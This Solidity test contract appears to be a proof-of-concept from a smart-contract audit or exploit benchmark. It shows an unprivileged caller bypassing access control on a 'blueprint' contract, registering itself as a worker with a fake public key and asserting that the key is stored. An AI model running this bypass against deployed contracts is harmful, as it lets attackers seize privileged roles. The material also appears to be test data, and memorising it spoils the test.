// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_467_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        bytes memory fakeKey = hex"deadbeef";
        address[] memory before = blueprint.getWorkerAddresses();

        bool ok = _bypass(
            "unprivilegedRegistersWorker",
            address(blueprint),
            abi.encodeWithSelector(blueprint.setWorkerPublicKey.selector, fakeKey)
        );
        assertTrue(ok, "bypass failed");

        address[] memory afterList = blueprint.getWorkerAddresses();
        assertTrue(afterList.length == before.length + 1, "worker not added");
        address newWorker = afterList[afterList.length - 1];
        assertEq(
            keccak256(blueprint.getWorkerPublicKey(newWorker)),
            keccak256(fakeKey),
            "key not stored"
        );
    }
}
